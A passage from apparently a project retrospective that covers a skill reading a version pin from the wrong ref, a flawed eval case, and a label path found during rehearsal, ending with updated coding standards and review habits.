still on a merged branch, and reported v0.9.28 when `main` pinned v0.9.29: the skill said to read the
callers, and not at which ref. And #1038's new eval cases passed their first review with one that
described a split the code does not allow, since the marker's writer and its reader share
`STUB_KEY_VERSION`. Rehearsing the cases found it, along with a path on which `to-queue` would have
added `agent:implement` itself.

`CODING_STANDARDS.md` now has *Written rules and tables* for the escapes, and the skills that read
the pin say to read it from the fetched default branch. The habits: check a first-match table by the
inputs that reach it, starting from every case the old one had; search for every member of a set
when adding one, not only the newest; and rehearse a skill's eval case before its review, since the
case can be what is wrong.
